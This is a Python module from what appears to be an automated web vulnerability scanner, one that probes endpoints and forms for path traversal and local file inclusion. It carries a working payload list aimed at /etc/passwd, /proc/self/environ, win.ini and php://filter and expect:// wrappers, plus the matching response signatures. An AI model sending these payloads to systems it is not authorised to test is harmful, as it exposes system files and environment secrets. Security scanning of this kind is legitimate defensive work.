"""Path Traversal / LFI Analyzer — tests for directory traversal and local file inclusion."""

from agents.analyzers.base_analyzer import BaseAnalyzer


class PathTraversalAnalyzer(BaseAnalyzer):
    name = "Path Traversal"
    category = "Path Traversal"

    async def analyze(self, attack_surface, state, scan_id, target_url, email):
        client = await self.get_client(follow_redirects=False)
        test_results = []

        traversal_payloads = [
            ("../../../etc/passwd", ["root:x:0", "root:*:0", "daemon:", "/bin/bash"]),
            ("..\\..\\..\\etc\\passwd", ["root:x:0"]),
            ("....//....//....//etc/passwd", ["root:x:0"]),
            ("..%2f..%2f..%2fetc%2fpasswd", ["root:x:0"]),
            ("..%252f..%252f..%252fetc%252fpasswd", ["root:x:0"]),
            ("%2e%2e/%2e%2e/%2e%2e/etc/passwd", ["root:x:0"]),
            ("../../../etc/hosts", ["localhost", "127.0.0.1"]),
            ("../../../proc/self/environ", ["PATH=", "HOME=", "USER="]),
            ("../../../windows/win.ini", ["[fonts]", "[extensions]"]),
            ("..\\..\\..\\windows\\win.ini", ["[fonts]"]),
            # Null byte bypass (legacy)
            ("../../../etc/passwd%00.jpg", ["root:x:0"]),
            ("../../../etc/passwd%00.html", ["root:x:0"]),
            # Wrapper-based LFI
            ("php://filter/convert.base64-encode/resource=/etc/passwd", ["cm9vd"]),  # base64 of "root"
            ("php://filter/convert.base64-encode/resource=index.php", ["PD9waHA"]),  # base64 of "<?php"
            ("file:///etc/passwd", ["root:x:0"]),
            ("expect://id", ["uid="]),
        ]

        # Params likely to accept file paths
        file_params = ["file", "path", "page", "template", "include", "doc", "document",
                       "folder", "root", "dir", "load", "read", "view", "content",
                       "filename", "filepath", "download", "img", "image", "src", "lang",
                       "locale", "layout", "theme", "module", "conf", "config"]

        try:
            for ep in attack_surface.endpoints:
                path = ep.get("path", "/")
                params = ep.get("params", [])
                full_url = self.build_url(target_url, path)

                has_file_param = any(p.lower() in file_params for p in params) if params else False
                path_suggests_file = any(w in path.lower() for w in
                    ["file", "download", "read", "view", "page", "template", "include", "load", "doc"])

                if not has_file_param and not path_suggests_file:
                    continue

                for payload, indicators in traversal_payloads:
                    # Build params with payload
                    test_params = {}
                    if has_file_param:
                        for p in params:
                            if p.lower() in file_params:
                                test_params[p] = payload
                    else:
                        test_params["file"] = payload
                        test_params["path"] = payload

                    await self.emit_attempt(scan_id, path, "GET", "Path Traversal", payload)

                    resp = await self.safe_get(client, full_url, params=test_params)
                    if not resp:
                        continue

                    body = resp.text.lower()
                    test_results.append({
                        "endpoint": path, "method": "GET",
                        "payload": payload,
                        "status": resp.status_code,
                        "body_snippet": body[:500],
                        "content_length": len(resp.text),
                    })

                    if any(ind.lower() in body for ind in indicators):
                        severity = "critical"
                        vuln_type = "Path Traversal"
                        if "php://" in payload or "expect://" in payload:
                            vuln_type = "Local File Inclusion (LFI)"
                        elif "proc/self" in payload:
                            vuln_type = "Path Traversal (Process Info Leak)"

                        matched = [ind for ind in indicators if ind.lower() in body]
                        await self.add_finding(state,
                            vuln_type, severity, path, "GET", payload,
                            f"File content leaked: matched [{', '.join(matched)}] (HTTP {resp.status_code})",
                            "CWE-22", email)
                        break

            # Also test POST endpoints with file params
            for form in attack_surface.forms:
                action = form.get("action", "")
                fields = form.get("fields", [])
                if not action:
                    continue

                field_names = [f.get("name", "") if isinstance(f, dict) else str(f) for f in fields]
                file_fields = [fn for fn in field_names if fn.lower() in file_params]

                if not file_fields:
                    continue

                full_url = self.build_url(target_url, action)
                for payload, indicators in traversal_payloads[:5]:
                    form_data = {fn: payload for fn in file_fields}
                    await self.emit_attempt(scan_id, action, "POST", "Path Traversal", payload)

                    resp = await self.safe_post(client, full_url, data=form_data)
                    if not resp:
                        continue

                    body = resp.text.lower()
                    test_results.append({
                        "endpoint": action, "method": "POST",
                        "payload": payload, "status": resp.status_code,
                        "body_snippet": body[:500],
                    })

                    if any(ind.lower() in body for ind in indicators):
                        await self.add_finding(state,
                            "Path Traversal", "critical",
                            action, "POST", payload,
                            f"File content in POST response: {payload}",
                            "CWE-22", email)
                        break

            await self.claude_analyze(scan_id, test_results, state, email)
        finally:
            await self.close_client()
